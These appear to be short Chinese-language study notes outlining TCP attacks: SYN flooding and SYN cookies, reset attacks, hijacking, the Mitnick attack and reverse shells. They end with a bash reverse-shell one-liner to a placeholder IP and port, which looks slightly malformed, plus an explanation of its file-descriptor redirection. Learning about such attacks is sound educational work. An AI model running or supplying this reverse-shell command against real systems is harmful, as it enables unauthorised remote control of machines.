核心内容：
- tcp：
  - 协议内容
- tcp attacks
  - 泛洪攻击（queue不同端口独立）
    - syn cookie 应对方案
  - reset 攻击
  - hijacking
  - mitnick 与 初始序列随机化
  - reverse shell





`/bin/bash -i /dev/tcp/<ip>/<port> 0<&1 2>&1`
这里的&就表示取文件描述符，而不是一个简单的文件。左边默认是描述符
`/dev/tcp`这种东西是linux的表示方法，一切皆文件。